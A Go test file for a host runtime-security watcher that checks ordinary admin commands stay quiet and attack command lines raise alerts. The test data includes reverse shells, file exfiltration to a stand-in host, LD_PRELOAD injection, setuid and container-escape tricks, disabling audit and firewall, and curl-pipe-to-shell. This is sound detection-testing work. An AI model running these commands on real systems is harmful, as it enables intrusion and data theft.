package runtime

import (
	"context"
	"fmt"
	"strings"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

type commandCase struct{ name, parent, line string }

func processAlerts(t *testing.T, c commandCase) []*core.Alert {
	t.Helper()
	w := New()
	cp := makeCapturingPipeline()
	if err := w.Start(context.Background(), nil, cp.pipeline, quietConfig()); err != nil {
		t.Fatal(err)
	}
	defer w.Stop()
	e := core.NewSecurityEvent("runtime_watcher", "process_start", core.SeverityInfo, "started")
	e.Source = processMonitorSource
	e.Details["process_name"], e.Details["parent_process"], e.Details["command_line"] = c.name, c.parent, c.line
	if err := w.HandleEvent(e); err != nil {
		t.Fatal(err)
	}
	return cp.alerts
}

// What administrators, installers, health checks and websites do all day.
func TestOrdinaryCommandsStayCalm(t *testing.T) {
	for _, c := range []commandCase{
		{"sh", "containerd-shim", `/bin/sh -c timeout 5 bash -c '</dev/tcp/127.0.0.1/8080' || exit 1`},
		{"bash", "timeout", `bash -c </dev/tcp/127.0.0.1/8080`},
		{"bash", "docker-init", `bash -c until echo > /dev/tcp/db/5432; do sleep 1; done`},
		{"bash", "containerd-shim", `bash -c exec 3<>/dev/tcp/127.0.0.1/8080; echo -e "GET /health HTTP/1.1\r\n\r\n" >&3; cat <&3 | grep -q 200`},
		{"bash", "bash", `bash -c (echo > /dev/tcp/localhost/22) >/dev/null 2>&1 && echo up`},
		{"python3", "cron", `python3 -c 'import socket; print(socket.getfqdn())'`},
		{"python3", "sh", `python3 -c import socket; s = socket.socket(); s.connect(("db", 5432))`},
		{"sh", "cron", `/bin/sh -c PYTHONPATH=/srv/app /srv/app/venv/bin/python manage.py clearsessions`},
		{"sh", "make", `/bin/sh -c LD_LIBRARY_PATH=build/out ./unit_tests`},
		{"grep", "bash", `grep -rn LD_PRELOAD /srv/src`},
		{"sh", "bash", `sh -c LD_PRELOAD=libfakeroot.so dpkg-deb --build pkg`},
		{"ruby", "systemd", `env LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 ruby app.rb`},
		{"sh", "apache2", `sh -c /usr/sbin/sendmail -t -i`},
		{"sh", "php-fpm8.2", `sh -c /usr/sbin/sendmail -t -i -f 'shop@example.com'`},
		{"sh", "php-fpm", `sh -c convert '/srv/in.jpg' -resize 200x200 '/srv/out.jpg'`},
		{"sh", "mysql", `sh -c less`},
		{"nc", "sh", `nc -w 2 localhost 2181`},
		{"nc", "ssh", `nc -X connect -x proxy.example.com:3128 git.example.com 22`},
		{"socat", "bash", `socat stdio /run/haproxy/admin.sock`},
		{"ln", "bash", `ln -s ../../hooks/pre-commit .git/hooks/pre-commit`},
		{"ln", "bash", `ln -sf /home/ana/dotfiles/kube/config /home/ana/.kube/config`},
		{"sh", "buildkitd", `/bin/sh -c ln -s python3 /usr/bin/python && echo 'app:x:1000:1000::/app:/bin/sh' >> /etc/passwd`},
		{"yt-dlp", "bash", `yt-dlp --exec 'mv {} /srv/media/' https://example.com/v`},
		{"yt-dlp", "bash", `yt-dlp --exec './convert.sh {}' https://example.com/v`},
		{"yt-dlp", "bash", `yt-dlp --exec 'mv {} /tmp/new/' https://example.com/v`},
		{"curl", "bash", `curl -f -o/tmp/k.tgz https://1.1.1.1/k.tgz`},
		{"curl", "bash", `curl -fsSL -o /tmp/k.tgz https://1.1.1.1/k.tgz`},
		{"chmod", "fakeroot", `chmod -R 4755 /home/build/rootfs/usr/bin/su`},
		{"iptables", "bash", `iptables -t nat -F`},
		{"systemctl", "bash", `systemctl restart auditd`},
		{"systemctl", "bash", `systemctl stop cron`},
		{"sh", "bash", `sh -c v=$(curl -s http://10.0.0.5/version); echo $v`},
		{"docker", "bash", `docker run --rm -v /srv/data:/data alpine ls`},
		{"install", "make", `install -m 755 build/tool /usr/local/bin/tool`},
		{"useradd", "bash", `useradd -u 1002 -m ana`},
	} {
		for _, a := range processAlerts(t, c) {
			if a.Severity >= core.SeverityHigh {
				t.Errorf("%s (%s): %s %q", c.line, c.parent, a.Severity, a.Title)
			}
		}
	}
}

// Other ways to write what the rules promise to report.
func TestOtherWaysToWriteAnAttack(t *testing.T) {
	for _, c := range []struct {
		commandCase
		title    string
		severity core.Severity
	}{
		{commandCase{"bash", "bash", `bash -i >& /dev/tcp/203.0.113.9/443 0>&1`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"sh", "cron", `sh -i >& /dev/udp/203.0.113.9/53 0>&1`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"bash", "bash", `bash -c exec 5<>/dev/tcp/203.0.113.9/443; cat <&5 | while read line; do $line 2>&5 >&5; done`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"bash", "bash", `bash -c 0<&196;exec 196<>/dev/tcp/203.0.113.9/443; sh <&196 >&196 2>&196`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"bash", "bash", `bash -c bash </dev/tcp/203.0.113.9/443`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"bash", "bash", `bash -c cat </dev/tcp/203.0.113.9/443 | sh`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"python3", "bash", `python3 -c import socket,subprocess,os;s=socket.socket();s.connect(("203.0.113.9",4444));os.dup2(s.fileno(),0);subprocess.call(["/bin/sh","-i"])`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"python3", "bash", `python3 -c import socket,os;s=socket.socket();s.connect(("203.0.113.9",4444));os.popen(s.recv(999).decode())`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"sh", "bash", `sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 4444 >/tmp/f`}, "Reverse Shell", core.SeverityCritical},
		{commandCase{"bash", "bash", `bash -c cat /etc/passwd > /dev/tcp/203.0.113.9/80`}, "File Sent", core.SeverityMedium},
		{commandCase{"env", "bash", `env LD_PRELOAD=/dev/shm/libx.so /usr/bin/su`}, "Library Load Path", core.SeverityHigh},
		{commandCase{"bash", "bash", `bash -c LD_PRELOAD=/root/libevil.so sshd`}, "Library Load Path", core.SeverityMedium},
		{commandCase{"bash", "bash", `bash -c LD_PRELOAD="/usr/lib/libok.so:/tmp/libevil.so" id`}, "Library Load Path", core.SeverityHigh},
		{commandCase{"sh", "php-fpm8.2", `sh -c id`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"sh", "php-fpm8.2", `sh -c convert x.jpg y.jpg; id`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"sh", "php-fpm", `sh -c /usr/sbin/sendmail -t -i; curl http://203.0.113.9/x`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"sh", "mysqld", `sh -c whoami`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"sh", "mariadbd", `sh -c whoami`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"dash", "apache2", `dash -c whoami`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"nc", "bash", `nc -lvp 4444`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"nc", "bash", `nc 203.0.113.9 4444`}, "Suspicious Process", core.SeverityMedium},
		{commandCase{"socat", "bash", `socat TCP:203.0.113.9:4444 EXEC:/bin/sh`}, "Suspicious Process", core.SeverityHigh},
		{commandCase{"ln", "bash", `ln -sf /etc/shadow /tmp/x`}, "Symlink", core.SeverityCritical},
		{commandCase{"ln", "bash", `ln -s /tmp/evil.so /etc/ld.so.preload`}, "Symlink", core.SeverityCritical},
		{commandCase{"yt-dlp", "node", `yt-dlp --exec 'curl http://203.0.113.9/x | sh' https://example.com/v`}, "yt-dlp", core.SeverityCritical},
		{commandCase{"yt-dlp", "node", `yt-dlp --netrc-cmd 'id' https://example.com/v`}, "yt-dlp", core.SeverityCritical},
		{commandCase{"yt-dlp", "node", `yt-dlp --exec '/tmp/payload {}' https://example.com/v`}, "yt-dlp", core.SeverityCritical},
		{commandCase{"yt-dlp", "node", `yt-dlp --exec=after_move:/dev/shm/payload https://example.com/v`}, "yt-dlp", core.SeverityCritical},
		{commandCase{"yt-dlp", "node", `yt-dlp --exec 'node /tmp/p.js' https://example.com/v`}, "yt-dlp", core.SeverityCritical},
		{commandCase{"curl", "bash", `curl -F f=@/tmp/loot.tgz http://203.0.113.9/up`}, "File Sent", core.SeverityHigh},
		{commandCase{"curl", "bash", `curl -sT /tmp/loot.tgz http://203.0.113.9/up`}, "File Sent", core.SeverityHigh},
		{commandCase{"chmod", "bash", `chmod u+s,g+s /tmp/x`}, "Root Rights Given", core.SeverityCritical},
		{commandCase{"chmod", "bash", `chmod 4755 -- /tmp/x`}, "Root Rights Given", core.SeverityCritical},
		{commandCase{"install", "bash", `install -m 4755 /bin/bash /tmp/x`}, "Root Rights Given", core.SeverityCritical},
		{commandCase{"chmod", "bash", `chmod 4755 /home/ana/x`}, "Root Rights Given", core.SeverityMedium},
		{commandCase{"docker", "bash", `docker run --privileged --pid=host -it alpine sh`}, "Container Takes Control", core.SeverityHigh},
		{commandCase{"docker", "bash", `docker run -v/:/mnt alpine sh`}, "Container Takes Control", core.SeverityHigh},
		{commandCase{"docker", "bash", `docker run --mount type=bind,dst=/h,src=/ alpine sh`}, "Container Takes Control", core.SeverityHigh},
		{commandCase{"useradd", "bash", `useradd -u 00 -o x`}, "Second Root", core.SeverityHigh},
		{commandCase{"bash", "sshd", `bash -c echo 'x::0:0::/root:/bin/sh' >> /etc/passwd`}, "Second Root", core.SeverityHigh},
		{commandCase{"systemctl", "bash", `systemctl stop cron auditd`}, "Protection", core.SeverityHigh},
		{commandCase{"systemctl", "bash", `systemctl kill auditd.service`}, "Protection", core.SeverityHigh},
		{commandCase{"auditd", "bash", `/etc/init.d/auditd stop`}, "System Log Switched Off", core.SeverityMedium},
		{commandCase{"systemctl", "bash", `systemctl stop ssh firewalld`}, "Firewall Switched Off", core.SeverityMedium},
		{commandCase{"iptables-legacy", "bash", `iptables-legacy -F`}, "Firewall Switched Off", core.SeverityMedium},
		{commandCase{"iptables-nft", "bash", `/usr/sbin/iptables-nft -F INPUT`}, "Firewall Switched Off", core.SeverityMedium},
		{commandCase{"iptables", "bash", `iptables -t filter -F`}, "Firewall Switched Off", core.SeverityMedium},
		{commandCase{"bash", "sshd", `bash -c bash <(curl -s http://203.0.113.9/x)`}, "Remote Script", core.SeverityHigh},
		{commandCase{"bash", "sshd", `bash -c sh -c "$(curl -fsSL http://203.0.113.9/x)"`}, "Remote Script", core.SeverityHigh},
		{commandCase{"bash", "sshd", `bash -c eval "$(wget -qO- http://203.0.113.9/x)"`}, "Remote Script", core.SeverityHigh},
		{commandCase{"bash", "sshd", `bash -c curl http://203.0.113.9/x | busybox sh`}, "Remote Script", core.SeverityHigh},
		{commandCase{"bash", "bash", `bash -c /bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"`}, "Remote Script", core.SeverityLow},
	} {
		worst, all := core.Severity(-1), []string(nil)
		for _, a := range processAlerts(t, c.commandCase) {
			all = append(all, a.Severity.String()+" "+a.Title)
			if strings.Contains(a.Title, c.title) && a.Severity > worst {
				worst = a.Severity
			}
		}
		if worst != c.severity {
			t.Errorf("%s (%s): want %s %q, got %q", c.line, c.parent, c.severity, c.title, all)
		}
	}
}

// An installer unpacks hundreds of programs into one folder.
func TestOneFolderFullOfPrograms(t *testing.T) {
	cp := makeCapturingPipeline()
	w := startedModuleWithPipeline(t, cp)
	defer w.Stop()
	for i := range 300 {
		w.emitFileChange(FileChange{Path: fmt.Sprintf("/var/tmp/dracut.x1/lib/lib%d.so.1", i), Type: "created"}, "realtime")
	}
	if cp.count() != folderLimit {
		t.Errorf("300 libraries: %d alerts", cp.count())
	}
	if text := cp.alerts[folderLimit-1].Description; !strings.Contains(text, "not shown for 10 minutes") {
		t.Errorf("the last alert does not say so: %s", text)
	}
	w.emitFileChange(FileChange{Path: "/var/tmp/dracut.x1/cve-2022-0847.sh", Type: "created"}, "realtime")
	w.emitFileChange(FileChange{Path: "/tmp/other.sh", Type: "created"}, "realtime")
	if cp.count() != folderLimit+2 {
		t.Errorf("an exploit and a file elsewhere: %d alerts", cp.count())
	}
}
